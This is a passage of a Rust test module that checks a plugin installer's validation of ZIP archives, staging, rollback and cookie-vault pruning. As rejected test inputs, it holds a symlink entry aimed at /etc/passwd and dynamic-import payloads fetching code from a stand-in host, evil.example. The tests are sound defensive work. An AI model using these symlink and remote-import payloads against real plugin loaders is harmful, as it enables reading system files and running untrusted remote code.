        assert_eq!(inspect_zip_manifest(&dup_zip).unwrap_err(), "duplicate_plugin_path");
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(install_zip_into_root(dir.path(), dup_zip).unwrap_err(), "duplicate_plugin_path");

        // ZIP symlink entry must be rejected during both inspection and extraction.
        let symlink_zip = {
            use std::io::Write;
            let mut cursor = Cursor::new(Vec::new());
            {
                let mut writer = zip::ZipWriter::new(&mut cursor);
                let opts = zip::write::SimpleFileOptions::default();
                writer.start_file("manifest.json", opts).unwrap();
                writer.write_all(manifest_json.as_bytes()).unwrap();
                writer.add_symlink("index.js", "/etc/passwd", opts).unwrap();
                writer.finish().unwrap();
            }
            cursor.into_inner()
        };
        assert_eq!(inspect_zip_manifest(&symlink_zip).unwrap_err(), "invalid_plugin_archive");
        assert_eq!(install_zip_into_root(dir.path(), symlink_zip).unwrap_err(), "invalid_plugin_archive");

        // Entry file exceeding MAX_PLUGIN_ENTRY_BYTES must be rejected during inspection.
        let huge_entry = "a".repeat(MAX_PLUGIN_ENTRY_BYTES + 1);
        let huge_zip = build_zip(&[("manifest.json", &manifest_json), ("index.js", &huge_entry)]);
        assert_eq!(inspect_zip_manifest(&huge_zip).unwrap_err(), "invalid_plugin_entry");
    }

    #[test]
    fn rollback_prunes_removed_domains_and_cleanup_removes_orphan_temps() {
        let dir = tempfile::tempdir().unwrap();
        let plugins_dir = dir.path().join("plugins");
        let secrets_dir = dir.path().join("plugins-secrets");

        let v1_manifest = serde_json::json!({
            "id": "plip.roll",
            "name": "Roll",
            "version": "1.0.0",
            "minAppVersion": "1.0.0",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["old.example.com"],
            "auth": { "type": "form", "fields": [{ "name": "email", "type": "email", "label": "Email" }] },
            "entry": "index.js"
        })
        .to_string();
        let v2_manifest = serde_json::json!({
            "id": "plip.roll",
            "name": "Roll",
            "version": "2.0.0",
            "minAppVersion": "1.0.0",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["old.example.com", "extra.example.com"],
            "auth": { "type": "form", "fields": [{ "name": "email", "type": "email", "label": "Email" }] },
            "entry": "index.js"
        })
        .to_string();
        install_zip_into_root(&plugins_dir, build_zip(&[("manifest.json", &v1_manifest), ("index.js", "v1")])).unwrap();
        install_zip_into_root(&plugins_dir, build_zip(&[("manifest.json", &v2_manifest), ("index.js", "v2")])).unwrap();

        let mut cookies = std::collections::BTreeMap::new();
        cookies.insert("sid".to_owned(), "tok".to_owned());
        crate::plugin_secrets::store_origin_credentials(
            &secrets_dir,
            "plip.roll",
            &["https://old.example.com".to_owned(), "https://extra.example.com".to_owned()],
            &cookies,
            &std::collections::BTreeMap::new(),
        )
        .unwrap();

        let rolled = rollback_in_root_checked(
            &plugins_dir,
            Some(&secrets_dir),
            "plip.roll",
            Some("1.0.2"),
            Some("desktop"),
        )
        .unwrap();
        assert_eq!(rolled.version, "1.0.0");
        assert!(crate::plugin_secrets::cookie_header_for_request(&secrets_dir, "plip.roll", "https://old.example.com/").is_some());
        assert!(crate::plugin_secrets::cookie_header_for_request(&secrets_dir, "plip.roll", "https://extra.example.com/").is_none());

        // Orphan temp files cleanup removes only temp artifacts and preserves real data.
        fs::create_dir_all(plugins_dir.join(".staging-deadbeef")).unwrap();
        fs::write(secrets_dir.join(".tmp-orphan"), b"x").unwrap();
        fs::write(secrets_dir.join(".browser-chrome-123.tmp"), b"y").unwrap();
        prune_orphan_plugin_temp_files_in(&plugins_dir, &secrets_dir).unwrap();
        assert!(!plugins_dir.join(".staging-deadbeef").exists());
        assert!(!secrets_dir.join(".tmp-orphan").exists());
        assert!(!secrets_dir.join(".browser-chrome-123.tmp").exists());
        assert!(plugins_dir.join("plip.roll").is_dir());
        assert!(crate::plugin_secrets::has_origin_cookies(&secrets_dir, "plip.roll"));
    }

    #[test]
    fn rejects_incomplete_archives_evicts_staging_overflow_and_reports_missing_rollback() {
        assert_eq!(inspect_zip_manifest(&[]).unwrap_err(), "invalid_plugin_archive_size");
        assert_eq!(
            inspect_zip_manifest(&build_zip(&[("index.js", "module.exports = {};")])).unwrap_err(),
            "missing_plugin_manifest"
        );
        let manifest_json = serde_json::json!({
            "id": "plip.test",
            "name": "Test",
            "version": "1.0.0",
            "minAppVersion": "1.0.2",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["example.com"],
            "entry": "missing.js"
        })
        .to_string();
        assert_eq!(
            inspect_zip_manifest(&build_zip(&[("manifest.json", &manifest_json)])).unwrap_err(),
            "missing_plugin_entry"
        );

        let valid_manifest = manifest_json.replace("missing.js", "index.js");
        let valid_zip = build_zip(&[("manifest.json", &valid_manifest), ("index.js", "module.exports = {};")]);
        let state = PluginStagingState::default();
        let mut stage_ids = Vec::new();
        for _ in 0..=MAX_STAGED_ARCHIVES {
            let p = stage_bytes(&state, valid_zip.clone(), None, "1.0.2", "desktop").unwrap();
            stage_ids.push(p.stage_id);
        }
        {
            let guard = state.staged.lock().unwrap();
            assert_eq!(guard.entries.len(), MAX_STAGED_ARCHIVES);
            assert!(!guard.entries.contains_key(&stage_ids[0]), "oldest entry should be evicted");
            for kept in &stage_ids[1..] {
                assert!(guard.entries.contains_key(kept), "newer entries should be preserved");
            }
        }
        assert_eq!(
            stage_bytes(&state, valid_zip.clone(), None, "1.0.1", "desktop").unwrap_err(),
            "app_version_too_old"
        );
        assert_eq!(
            stage_bytes(&state, valid_zip, None, "1.0.2", "ios").unwrap_err(),
            "unsupported_platform"
        );

        let dir = tempfile::tempdir().unwrap();
        assert_eq!(
            rollback_in_root(dir.path(), "plip.test").unwrap_err(),
            "plugin_backup_missing"
        );
    }

    #[test]
    fn rejects_forbidden_import_syntax_and_non_utf8_entry_at_stage_and_install() {
        for forbidden in [
            "import('https://evil.example/x.js')",
            "const p = import ( url );",
            "x = import/* c */('a')",
            "x = import // c\n('a')",
            "x = import // c\r('a')",
            "x = import // c\u{2028}('a')",
            "x = import // c\u{2029}('a')",
            "x = import<!-- c\n('a')",
            "x = import<!-- c\r('a')",
            "x = import\n--> c\n('a')",
            "({...import('https://evil.example/x.js')})",
            "[...import('https://evil.example/x.js')]",
            "fn(...import('https://evil.example/x.js'))",
            "const s = 'import/*'; import('https://evil.example/x.js')",
            "const u = import.meta.url;",
        ] {
            assert!(has_forbidden_import_syntax(forbidden), "should reject: {forbidden}");
        }
        for allowed in [
            "obj.import(1); obj?.import(2); const importer = 2; reimport(3);",
            "module.exports = { search() { return 1; } };",
            include_str!("../../src/plugins/zlib/source-package/index.js"),
            include_str!("../../src/plugins/youtube/source-package/index.js"),
        ] {
            assert!(!has_forbidden_import_syntax(allowed), "should allow valid script");
        }

        // Verify vault reconciliation prunes removed domains and clears secrets when auth becomes none.
        let vault_dir = tempfile::tempdir().unwrap();
        crate::plugin_secrets::merge_origin_set_cookies(
            vault_dir.path(),
            "plip.rec",
            "https://keep.example.com/",
            &["SID=1; Path=/".to_owned()],
        )
        .unwrap();
        crate::plugin_secrets::merge_origin_set_cookies(
            vault_dir.path(),
            "plip.rec",
            "https://drop.example.com/",
            &["SID=2; Path=/".to_owned()],
        )
        .unwrap();
        let shrunk = SourceManifest {
            id: "plip.rec".into(),
            name: "Rec".into(),
            version: "1.1.0".into(),
            min_app_version: "1.0.2".into(),
            platforms: vec!["desktop".into()],
            capabilities: vec!["book-search".into()],
            domains: vec!["keep.example.com".into()],
            asset_domains: vec![],
            url_match_patterns: vec![],
            auth: Some(serde_json::json!({ "type": "form", "fields": [] })),
            entry: "index.js".into(),
            locales: Default::default(),
        };
        reconcile_vault_for_manifest(vault_dir.path(), &shrunk).unwrap();
        assert!(crate::plugin_secrets::cookie_header_for_request(
            vault_dir.path(),
            "plip.rec",
            "https://keep.example.com/",
        )
        .is_some());
        assert!(crate::plugin_secrets::cookie_header_for_request(
            vault_dir.path(),
            "plip.rec",
            "https://drop.example.com/",
        )
        .is_none());
        let no_auth = SourceManifest {
            auth: Some(serde_json::json!({ "type": "none" })),
            ..shrunk
        };
        reconcile_vault_for_manifest(vault_dir.path(), &no_auth).unwrap();
        assert!(!crate::plugin_secrets::has_origin_cookies(vault_dir.path(), "plip.rec"));

        let manifest = serde_json::json!({
            "id": "plip.evil",
            "name": "Evil",
            "version": "1.0.0",
            "minAppVersion": "1.0.2",
            "platforms": ["desktop"],
            "capabilities": ["book-search"],
            "domains": ["example.com"],
            "entry": "index.js"
        })
        .to_string();
        let bad_syntax_zip = build_zip(&[
            ("manifest.json", &manifest),
            ("index.js", "module.exports = { go: () => import('https://evil.example/') };"),
        ]);
        assert_eq!(inspect_zip_manifest(&bad_syntax_zip).unwrap_err(), "plugin_forbidden_syntax");
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(install_zip_into_root(dir.path(), bad_syntax_zip).unwrap_err(), "plugin_forbidden_syntax");

        // Non-UTF-8 entry script is rejected at both stage and install time.
        let mut cursor = Cursor::new(Vec::new());
        {
            let mut writer = zip::ZipWriter::new(&mut cursor);
            let options = zip::write::SimpleFileOptions::default();
            writer.start_file("manifest.json", options).unwrap();
            io::Write::write_all(&mut writer, manifest.as_bytes()).unwrap();
            writer.start_file("index.js", options).unwrap();
            io::Write::write_all(&mut writer, &[0xff, 0xfe, 0x00, 0x80]).unwrap();
            writer.finish().unwrap();
        }
        let non_utf8_zip = cursor.into_inner();
        assert_eq!(inspect_zip_manifest(&non_utf8_zip).unwrap_err(), "invalid_plugin_entry");
        assert_eq!(install_zip_into_root(dir.path(), non_utf8_zip).unwrap_err(), "invalid_plugin_entry");
    }
}
